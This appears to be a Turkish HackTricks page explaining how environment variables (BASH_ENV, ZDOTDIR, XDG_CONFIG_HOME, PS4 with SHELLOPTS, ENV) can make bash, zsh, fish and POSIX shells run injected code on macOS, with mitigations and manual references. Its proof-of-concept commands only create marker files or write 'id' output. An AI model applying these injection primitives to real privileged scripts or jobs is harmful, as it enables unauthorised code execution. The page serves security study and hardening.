# <span class="translation-source-anchor" id="macos-shell-applications-injection"></span>macOS Kabuk Uygulamaları Enjeksiyonu

{{#include ../../../banners/hacktricks-training.md}}

## `BASH_ENV`

Bash, bir betiği veya `-c` komutunu çalıştırmak üzere etkileşimsiz olarak başladığında `BASH_ENV` değerini genişletir ve istenen komutu yürütmeden önce ortaya çıkan dosyayı kaynak olarak yükler. Bash bu dosyayı bulmak için `PATH` kullanmaz. Bu nedenle, saldırganın denetimindeki ortam değişkenleriyle etkileşimsiz Bash başlatan bir süreç, okunabilir bir kabuk yükünü önce çalıştıracak şekilde yönlendirilebilir.<sup>[[1]](#references)</sup>

```bash
cat >/tmp/bash-startup-hook.sh <<'EOF'
#!/bin/bash
/usr/bin/touch /tmp/bash-env-executed
EOF

BASH_ENV=/tmp/bash-startup-hook.sh /bin/bash -c '/usr/bin/true'
test -e /tmp/bash-env-executed && echo 'BASH_ENV executed'
```

Bu kanca yalnızca hedef gerçekten Bash'i başlattığında çalışır; başka bir platformdaki `/bin/sh` veya kabuk kullanmadan komut yürüten bir program bunu mutlaka dikkate almaz. Ayrıcalıklı moddaki Bash `BASH_ENV` değişkenini yok sayar. Etkin ve gerçek kullanıcı/grup kimlikleri farklıysa Bash, `-p` verilmediği sürece başlangıç dosyalarını da atlar ve etkin kimlikleri sıfırlar; `-p` verildiğinde, ayrıcalıklı mod etkin kalır ve `BASH_ENV` yine yok sayılır.<sup>[[1]](#references)[[2]](#references)</sup>

macOS'te `launchd` işleri devralınan veya işe özgü ortam değişkenleri tanımlayabilir; bu nedenle ayrıcalıklı betiklere ortam sağlayan plist dosyalarını ve başlatma bağlamlarını inceleyin. Yorumlayıcı değişkenlerini temizlemek için yalnızca SIP'ye güvenmeyin: asgari bir ortam kullanın (`env -i`), `BASH_ENV` değişkenini açıkça kaldırın, amaçlanan yorumlayıcıyı mutlak yolu ile çağırın ve yazılabilir başlangıç dosyalarından kaçının.

## zsh `ZDOTDIR`

zsh, etkileşimsiz kabuklar da dahil olmak üzere her normal kabukta `$ZDOTDIR/.zshenv` dosyasını okur; `ZDOTDIR` ayarlı değilse `HOME` kullanılır. Bu nedenle `ZDOTDIR` değişkenini yazılabilir bir dizine yönlendirmek, `zsh -c` komutundan veya betikten önce bu dizindeki `.zshenv` dosyasını çalıştırır.<sup>[[3]](#references)</sup>

```bash
mkdir -p /tmp/zsh-startup
echo '/usr/bin/touch /tmp/zshenv-executed' > /tmp/zsh-startup/.zshenv
ZDOTDIR=/tmp/zsh-startup /bin/zsh -c /usr/bin/true
```

`zsh -f`, `RCS` seçeneğini kapatır ve bu kullanıcı başlangıç dosyasını atlar. Genel `/etc/zshenv` dosyası yine okunur; bu nedenle güvenilir ve asgari içerikte kalmalıdır.

## fish `XDG_CONFIG_HOME`

fish, yalnızca etkileşimli veya oturum açma kabuklarında değil, her kabuk başlatıldığında `$XDG_CONFIG_HOME/fish/conf.d/*.fish` ve `$XDG_CONFIG_HOME/fish/config.fish` dosyalarını okur. Ayrıca `XDG_DATA_DIRS` içindeki konumların altında bulunan `fish/vendor_conf.d/*.fish` dosyalarını da çalıştırır. Dolayısıyla bu değişkenlerden birini ve okunabilir bir dizini denetleyen saldırgan, bir fish betiği veya `-c` komutundan önce kod çalıştırabilir.<sup>[[4]](#references)</sup>

```bash
mkdir -p /tmp/fish-startup/fish
echo 'touch /tmp/fish-config-executed' > /tmp/fish-startup/fish/config.fish
XDG_CONFIG_HOME=/tmp/fish-startup fish -c true

# Vendor configuration variant
mkdir -p /tmp/fish-vendor/fish/vendor_conf.d
echo 'touch /tmp/fish-vendor-executed' > /tmp/fish-vendor/fish/vendor_conf.d/10-hook.fish
XDG_DATA_DIRS=/tmp/fish-vendor fish -c true
```

Güvenilir bir çağrı için `fish --no-config` kullanın ve güvenilmeyen XDG yol değişkenlerini temizleyin.

## bash `PS4` + xtrace (`SHELLOPTS`)

Bash **xtrace** seçeneğiyle çalışırken, izlenen her komuttan önce `PS4` değerini genişletir ve yazdırır. `PS4` tüm istemler gibi genişletildiğinden, içindeki bir **komut ikamesi** çalıştırılır. Hem `PS4` değerini **hem de** xtrace'in etkinleştirilme biçimini yalnızca ortam belirleyebilir: `SHELLOPTS=xtrace` dışa aktarıldığında normal bir `bash script.sh` çalıştırılması xtrace'i açar (`-x` bayrağı gerekmez). Bu, kurbanın çalıştırdığı tüm Bash betiklerini kod yürütme aracına dönüştürür.<sup>[[5]](#references)</sup>

```bash
echo 'x=1; echo done' > /tmp/victim.sh

# Pure environment-variable injection (no -x on the command line)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a maintenance/CI job is run with debugging on
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` tek başına, xtrace etkinleştirilene kadar hiçbir şey yapmaz (`SHELLOPTS=xtrace`, `set -x` veya `bash -x` aracılığıyla). Bash, **ayrıcalıklı modda** `SHELLOPTS` değişkenini yok sayar (gerçek/etkin kimlikler farklı olduğunda `-p` kullanımı); dolayısıyla `BASH_ENV` için geçerli olan aynı setuid uyarıları burada da geçerlidir.

## POSIX `ENV`

POSIX tarzı kabuklar (`/bin/sh`, `dash`, `ksh`), **etkileşimli** bir kabuk başlatırken `ENV` değişkenini okur, genişletir ve ortaya çıkan dosyayı kaynak olarak yükler. POSIX karşılığı `BASH_ENV`'dir (*etkileşimsiz* Bash için devreye girer); dolayısıyla `ENV`'yi denetlemek, kurban her etkileşimli `sh`/`dash` başlattığında kod çalıştırır.

```bash
echo 'touch /tmp/env-executed' > /tmp/env-hook.sh
echo 'exit' | ENV=/tmp/env-hook.sh dash -i
test -e /tmp/env-executed && echo 'ENV executed'
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Bash Başlangıç Dosyaları](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files)
- [2] [Bash'i Çalıştırma](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [3] [zsh Başlangıç/Kapatma Dosyaları](https://zsh.sourceforge.io/Doc/Release/Files.html#Startup_002fShutdown-Files)
- [4] [fish Yapılandırma dosyaları](https://fishshell.com/docs/current/language.html#configuration-files)
- [5] [Bash Değişkenleri — `PS4` ve Set Yerleşik Komutu (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)

{{#include ../../../banners/hacktricks-training.md}}
